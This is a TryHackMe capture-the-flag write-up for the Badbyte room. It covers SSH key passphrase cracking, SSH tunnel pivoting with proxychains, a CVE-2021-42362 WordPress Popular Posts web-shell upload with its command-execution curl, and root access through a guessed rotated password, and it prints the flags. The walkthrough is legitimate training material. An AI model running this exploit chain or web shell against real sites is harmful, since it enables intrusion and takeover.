---
title: "Badbyte"
description: "A pivoting boot2root that starts with an encrypted SSH key on a non-standard port, moves through a dynamic SSH tunnel to a hidden WordPress site, exploits WordPress Popular Posts 5.3.2 for RCE, and finishes by guessing a rotated password for root."
difficulty: "Medium"
tags: ["TryHackMe", "Linux", "SSH", "John the Ripper", "Port Forwarding", "Proxychains", "WordPress", "CVE-2021-42362", "Privilege Escalation"]
date: "2026-12-02"
---

## Overview

Badbyte is a TryHackMe boot2root built around four linked ideas: recovering an SSH private key from an unusual port, cracking its passphrase, pivoting through an SSH tunnel into a loopback-only web stack, and chaining a WordPress plugin vulnerability with a predictable password change.

The external scan shows only two open ports: `22/SSH` and `30024` (reported as `unknown` by `-sV`). The non-standard port is the starting point for recovering `id_rsa` and a note signed by `errorcauser`. John the Ripper cracks the key's passphrase (`cupcake`), giving an SSH login as `errorcauser`. From that session, dynamic port forwarding plus `proxychains` exposes the machine's loopback services: SSH, WordPress 5.3.2 on port 80, and MySQL on port 3306. Local port forwarding brings WordPress to the attacker's browser, where the Popular Posts 5.3.2 plugin's authenticated arbitrary file upload (CVE-2021-42362) produces a web shell and the user flag. Finally, an old password left behind by the user suggests a simple year-based rotation for root.

The local room folder preserves both Nmap scans, the encrypted private key and its John hash, the cracked passphrase, the WordPress RCE script, and both flags. Where a step is only documented by the official room tasks rather than a local capture, this writeup says so explicitly.

![Badbyte attack chain from SSH key to root](/assets/screenshots/badbyte/attack-chain.svg)

## Room Information

| Field | Value |
|-------|-------|
| Platform | TryHackMe |
| Room | Badbyte |
| Difficulty | Medium |
| Target | `10.49.164.48` at scan time (instance-specific) |
| External ports | 22/SSH, 30024/unknown |
| Internal (loopback) ports | 22/SSH, 80/WordPress 5.3.2, 3306/MySQL 8.0.39 |
| Username | `errorcauser` |
| SSH key passphrase | `cupcake` |
| Pivot | `ssh -D 1337` + `proxychains4`, then `ssh -L 80:127.0.0.1:80` |
| Web vulnerability | WordPress Popular Posts <= 5.3.2 authenticated arbitrary file upload → RCE |
| RCE CVE | CVE-2021-42362 |
| Old password | `G00dP@$sw0rd2020` *(local `cth.pass`)* |
| User flag | `THM{227906201d17d9c45aa93d0122ea1af7}` *(local)* |
| Root flag | `THM{ad485b44f63393b6a9225974909da5fa}` *(local)* |

## Enumeration

### External Nmap Scan

```bash
nmap -sV -oN nmap.txt -Pn 10.49.164.48
```

```text
PORT      STATE SERVICE REASON
22/tcp    open  ssh     syn-ack ttl 62
30024/tcp open  unknown syn-ack ttl 62
```

Only two ports respond. The identical TTL (`62`) indicates both ports belong to the same host. The low port is standard SSH; the high port is the room's foothold clue. The official room also suggests a full port scan followed by `-A` on the discovered ports:

```bash
nmap -p- -vv MACHINE_IP
nmap -A -p 22,30024 MACHINE_IP
```

![Official room card: 2 open ports](/assets/screenshots/badbyte/ports-card.png)

### Investigating Port 30024

Nmap's version detection labels `30024/tcp` as `unknown`, meaning no standard protocol fingerprint matched. Interactive probing is therefore the next step:

```bash
nc -v 10.49.164.48 30024
curl -v http://10.49.164.48:30024/
```

The local folder contains the two artifacts obtained at this stage:

- `note.txt`:

  ```text
  I always forget my password. Just let me store an ssh key here.
  - errorcauser
  ```

- `id_rsa`: a PEM-encoded RSA private key with `Proc-Type: 4,ENCRYPTED` and `DEK-Info: DES-EDE3-CBC,25B4B9725AB330EC`.

The note gives the username (`errorcauser`) and explains why an encrypted private key is available before authentication. The local files do not include a packet capture or transcript of port 30024, so the exact service banner or command used to download the two files cannot be verified from local evidence; Nmap's `unknown` label and the recovered files are what the folder establishes.

## Initial Access — Cracking the SSH Key

Before using an OpenSSH private key, restrict its permissions:

```bash
chmod 600 id_rsa
```

OpenSSH rejects keys that are readable by group or others.

### Convert the Key for John the Ripper

An encrypted PEM private key cannot be fed directly to `john`; first convert it into John's `sshng` format:

```bash
python3 /usr/share/john/ssh2john.py id_rsa > key.hash
head -c 120 key.hash
```

The local `key.hash` begins:

```text
id_rsa:$sshng$0$8$25B4B9725AB330EC$1192$2c620d07aa222da1a10e0af90f4...
```

Notice `25B4B9725AB330EC` — the exact eight-byte CBC IV from the key's `DEK-Info` header. That confirms `key.hash` was generated from this `id_rsa`.

### Crack the Passphrase

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt key.hash
john --show key.hash
```

The local `passphrase.txt` records the recovered passphrase:

```text
cupcake
```

This can be verified offline without touching the target:

```bash
ssh-keygen -y -P 'cupcake' -f id_rsa
```

It prints the corresponding `ssh-rsa AAAA...` public key. Trying `G00dP@$sw0rd2020` instead produces `Load key "id_rsa": incorrect passphrase supplied to decrypt private key`, so the key passphrase and the later password are distinct secrets.

### SSH Login

```bash
ssh -i id_rsa errorcauser@10.49.164.48
# Enter passphrase for 'id_rsa': cupcake
```

This grants a shell as `errorcauser` on the external machine.

### Why the foothold works

The room deliberately places an encrypted private key and the owner's username on an exposed auxiliary port. Encryption only protects the key at rest: once the key material is in the attacker's hands, an offline wordlist attack has no rate limit or account lockout. A short, dictionary-based passphrase like `cupcake` falls quickly.

## Pivoting — Dynamic Port Forwarding

From the `errorcauser` shell, the interesting services are bound to the machine's loopback interface rather than exposed externally. SSH's `-D` flag turns the SSH connection into a local SOCKS5 proxy: traffic sent to that proxy is tunneled and originates from the remote host.

Keep the SSH session open and start a dynamic tunnel from Kali:

```bash
ssh -i id_rsa -N -D 1337 errorcauser@10.49.164.48
```

`-N` avoids opening an interactive shell; `-D 1337` listens locally on TCP 1337.

Configure `proxychains4` (`/etc/proxychains4.conf` on Debian/Kali) to use that SOCKS5 proxy. Comment out the default Tor line and append the new proxy at the end of the proxy list:

```text
#socks4  127.0.0.1 9050
socks5   127.0.0.1 1337
```

![Official room proxychains configuration line](/assets/screenshots/badbyte/proxychains-line.png)

The local `learned_concepts` file calls out the exact trap here: leaving the strict/default proxy chain active prevents `proxychains` from using the dynamic tunnel. Comment out unused lines and ensure `socks5 127.0.0.1 1337` is the active entry.

### Enumerating the Internal Services

The official room suggests:

```bash
proxychains nmap -sT 127.0.0.1
```

`-sT` (full TCP connect) is required because a SYN scan through a SOCKS proxy does not work reliably. The local folder also preserves a shell-only discovery loop:

```bash
proxychains4 bash -c 'for p in {1..10000}; do (echo >/dev/tcp/127.0.0.1/$p) >/dev/null 2>&1 && echo "Port $p open"; done'
```

The local `nmap2.txt` captures the result of scanning `127.0.0.1` through the tunnel:

```text
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
|_http-generator: WordPress 5.3.2
|_http-title: BadByte &#8211; You&#039;re looking at me, but they are lookin...
3306/tcp open  mysql
| mysql-info:
|   Version: 8.0.39-0ubuntu0.20.04.1
|_  Auth Plugin Name: caching_sha2_password
```

Three loopback services are live:

| Port | Service | Notes |
|------|---------|-------|
| 22 | SSH | Remote host key (`3072` bit RSA) |
| 80 | HTTP | WordPress 5.3.2, site title "BadByte" |
| 3306 | MySQL | 8.0.39, auto-generated 2021 certificate (`MySQL_Server_5.7.33_...`) |

The 2021 certificate date matches the 2021-03-24 timestamps on `id_rsa` and `note.txt`, corroborating that all of these artifacts come from the same Badbyte VM build.

### Local Port Forwarding to WordPress

To browse the internal web server with normal tools (without routing every browser request through `proxychains`), create a local forward:

```bash
sudo ssh -i id_rsa -N -L 80:127.0.0.1:80 errorcauser@10.49.164.48
```

Port 80 is privileged, hence `sudo` (as the official hint notes). To avoid root privileges on Kali, use a high local port instead:

```bash
ssh -i id_rsa -N -L 8080:127.0.0.1:80 errorcauser@10.49.164.48
```

Then open `http://127.0.0.1` (or `http://127.0.0.1:8080`) to reach the WordPress site.

### Why the pivot works

SSH can carry arbitrary TCP traffic over an authenticated, encrypted connection. Dynamic forwarding (`-D`) gives a general-purpose SOCKS proxy for discovery, while local forwarding (`-L`) maps one specific remote service to a local port for direct interaction. Because the web server and database only listen on loopback, they are invisible to an external scan until the tunnel exists.

## Initial Web Access & RCE — WordPress Popular Posts

The internal CMS is **WordPress 5.3.2**. The official room directs you to scan the CMS for vulnerable plugins (for example with `wpscan` or Nmap's WordPress scripts) and notes that a Metasploit module is also available.

The local `payload` file is Simone Cristofaro's public proof of concept for **WordPress Popular Posts <= 5.3.2 authenticated remote code execution**, tracked as **CVE-2021-42362** (NVD: arbitrary file upload in `~/src/Image.php` due to insufficient input file type validation, exploitable by Contributor-level users and above). Its header lists the prerequisites:

- WordPress Popular Posts widget active (e.g., in the footer),
- PHP `gd` extension enabled so the plugin generates thumbnails,
- an authenticated account with the **Contributor** role or higher.

The script's logic explains why the bug is so powerful:

1. Authenticate to `wp-login.php` with a Contributor+ account and obtain session cookies.
2. Upload a web shell named `exploit.gif.php` (a GIF-prefixed PHP form using `system($_GET['cmd'])`) to a third-party file host, obtaining an HTTPS URL that contains the file name.
3. In the Popular Posts settings, set `thumb_source` to `custom_field` with `thumb_field = wpp_thumbnail` and clear the thumbnail cache using `wpp-admin-token`.
4. Publish a new post and add a custom field `wpp_thumbnail` pointing at the remote `exploit.gif.php` URL.
5. Generate views for the post via the plugin's `wordpress-popular-posts/v1/popular-posts` REST endpoint so it enters the popular posts list.
6. The plugin downloads the "thumbnail" URL and saves it under `wp-content/uploads/wordpress-popular-posts/<post_ID>_exploit.gif.php`. The `.php` extension means Apache executes it as PHP.

A typical invocation of the local script is:

```bash
python3 payload -t 127.0.0.1 -p 8080 -w / -U <wp_user> -P <wp_password>
```

The script then prints the webshell URL:

```text
http://127.0.0.1:8080/wp-content/uploads/wordpress-popular-posts/<post_ID>_exploit.gif.php
```

From there, command execution is straightforward:

```bash
curl 'http://127.0.0.1:8080/wp-content/uploads/wordpress-popular-posts/<post_ID>_exploit.gif.php?cmd=id'
```

The local folder does **not** contain the WordPress username/password or a command transcript showing how they were obtained. Given the internal MySQL service on port 3306, the intended route is likely to inspect the WordPress database (for example `wp_users` hashes, cracked with John/hashcat) or use credentials found elsewhere in the room; the room's official text also allows using a Metasploit module instead of the PoC. Those credential details are not verified locally, so they are deliberately left as `<wp_user>` and `<wp_password>` here.

The official Task 5 also asks for the CVE of a **directory traversal** vulnerability alongside the RCE CVE. The RCE is confirmed locally and by NVD as **CVE-2021-42362**; no directory-traversal CVE or corresponding artifact is recorded in the local folder, and I could not verify one against the authoritative advisories for this plugin version. That specific answer is therefore not invented here.

### Why the exploit works

WordPress Popular Posts trusts a URL supplied through a post custom field and uses the remote file name when saving the generated thumbnail. It neither restricts the downloaded content type nor strips dangerous extensions. Because a Contributor can set custom fields on a post, a low-privileged authenticated user can make the server fetch and store a PHP file inside the web root. The PHP `gd` extension and an active Popular Posts widget are required because thumbnail generation is the code path that performs the download.

Read the user flag from the CMS user's home directory:

```bash
cat /home/errorcauser/user.txt
```

```text
THM{227906201d17d9c45aa93d0122ea1af7}
```

This value is present in the local `user.txt` artifact.

## Privilege Escalation — Password Rotation

The official Task 6 explains the final step: the user left a password behind accidentally, and management now requires SSH sessions to be logged and passwords to be rotated. It gives a concrete example of the pattern — changing `Goodpassword2019` to `Goodpassword2020` — and asks for the user's **old** password and the root flag.

The local `cth.pass` file preserves the old password:

```text
G00dP@$sw0rd2020
```

A password derived from a fixed base string plus the year is trivial to predict once one year's value is known. Incrementing the year from `2020` to `2021` gives the likely new root password `G00dP@$sw0rd2021`:

```bash
su root
# Password: G00dP@$sw0rd2021
cat /root/root.txt
```

```text
THM{ad485b44f63393b6a9225974909da5fa}
```

The root flag is verified in the local `root.txt` artifact. The exact location where `G00dP@$sw0rd2020` was left on the VM and the exact incremented root password are not captured in the local folder; the `2021` value is an inference from the room's explicit `2019 → 2020` example and the local `G00dP@$sw0rd2020` string.

The official room's password hint is illustrated below.

![Official room illustration accompanying the password-rotation hint](/assets/screenshots/badbyte/password-hint.png)

### Why the escalation works

Predictable password rotation provides no real protection against someone who has already seen a previous password. Adding logging around SSH sessions detects reuse after the fact but does not stop an attacker who can guess the next value. Long, unique, randomly generated passwords stored in a password manager (or, better, SSH keys with disabled password authentication for root) avoid this failure mode.

## Flags

| Flag | Value | Evidence |
|------|-------|----------|
| User | `THM{227906201d17d9c45aa93d0122ea1af7}` | Local `user.txt` |
| Root | `THM{ad485b44f63393b6a9225974909da5fa}` | Local `root.txt` |

## Commands Used

| Command | Purpose |
|---------|---------|
| `nmap -sV -oN nmap.txt -Pn 10.49.164.48` | Discover external ports 22 and 30024 |
| `nmap -A -p 22,30024 MACHINE_IP` | Deeper service enumeration |
| `nc -v 10.49.164.48 30024` | Probe the unknown foothold port |
| `chmod 600 id_rsa` | Fix private key permissions for OpenSSH |
| `python3 /usr/share/john/ssh2john.py id_rsa > key.hash` | Convert encrypted key to John format |
| `john --wordlist=/usr/share/wordlists/rockyou.txt key.hash` | Crack the key passphrase (`cupcake`) |
| `ssh-keygen -y -P 'cupcake' -f id_rsa` | Verify the passphrase offline |
| `ssh -i id_rsa errorcauser@10.49.164.48` | Initial SSH login |
| `ssh -i id_rsa -N -D 1337 errorcauser@10.49.164.48` | Create a dynamic SOCKS5 tunnel |
| `proxychains4 bash -c 'for p in {1..10000}; ...'` | Scan remote loopback ports through the tunnel |
| `proxychains nmap -sT 127.0.0.1` | Identify internal services (22, 80, 3306) |
| `sudo ssh -i id_rsa -N -L 80:127.0.0.1:80 errorcauser@10.49.164.48` | Forward internal WordPress to localhost |
| `python3 payload -t 127.0.0.1 -p 8080 -w / -U <wp_user> -P <wp_password>` | Exploit CVE-2021-42362 to drop a web shell |
| `curl '.../exploit.gif.php?cmd=id'` | Run commands through the uploaded shell |
| `su root` | Switch to root with the rotated password |
| `cat /root/root.txt` | Read the root flag |

## Lessons Learned

**Non-standard ports can be deliberate footholds.** Port 30024 was labeled `unknown` by Nmap, but interacting with it yielded the SSH key and the username that unlocked the machine.

**Offline hash cracking bypasses login controls.** Once an encrypted private key is exposed, the only remaining barrier is its passphrase. John the Ripper can test candidates at high speed without generating SSH auth failures.

**SSH tunnels turn a single login into network access.** `-D` plus `proxychains` discovered services bound only to loopback; `-L` exposed the web application to normal browser and CLI tools. Remember to disable unused proxy entries in `proxychains.conf` and to use `-sT` for Nmap over SOCKS.

**File-upload validation must check content and destination.** WordPress Popular Posts trusted a remote thumbnail URL and kept a `.php` extension, turning a Contributor-level custom field into arbitrary PHP execution (CVE-2021-42362). Keep plugins updated and restrict uploads by extension, MIME type, and destination.

**Rotate passwords with unique secrets.** Incrementing the year in `G00dP@$sw0rd2020` made the new password guessable from the old one. Use high-entropy, independent passwords and prefer key-based authentication for administrative accounts.

## References

- [TryHackMe — Badbyte](https://tryhackme.com/room/badbyte) — official room tasks and illustrations used in this post
- [NVD — CVE-2021-42362](https://nvd.nist.gov/vuln/detail/CVE-2021-42362)
- [PacketStorm — WordPress Popular Posts 5.3.2 Remote Code Execution](http://packetstormsecurity.com/files/165376/WordPress-Popular-Posts-5.3.2-Remote-Code-Execution.html)
- [NinTechNet — Improper input validation fixed in WordPress Popular Posts](https://blog.nintechnet.com/improper-input-validation-fixed-in-wordpress-popular-posts-plugin/)
- [Openwall — ssh2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/ssh2john.py)
- [OpenSSH — ssh(1) port forwarding](https://man.openbsd.org/ssh#D)
- [Proxychains-ng](https://github.com/rofl0r/proxychains-ng)
- [TunnelsUp — SSH Local Port Forwarding diagram](https://www.tunnelsup.com/ssh-port-forwarding/)
- [WPScan — WordPress Popular Posts vulnerabilities](https://wpscan.com/plugin/wordpress-popular-posts/)
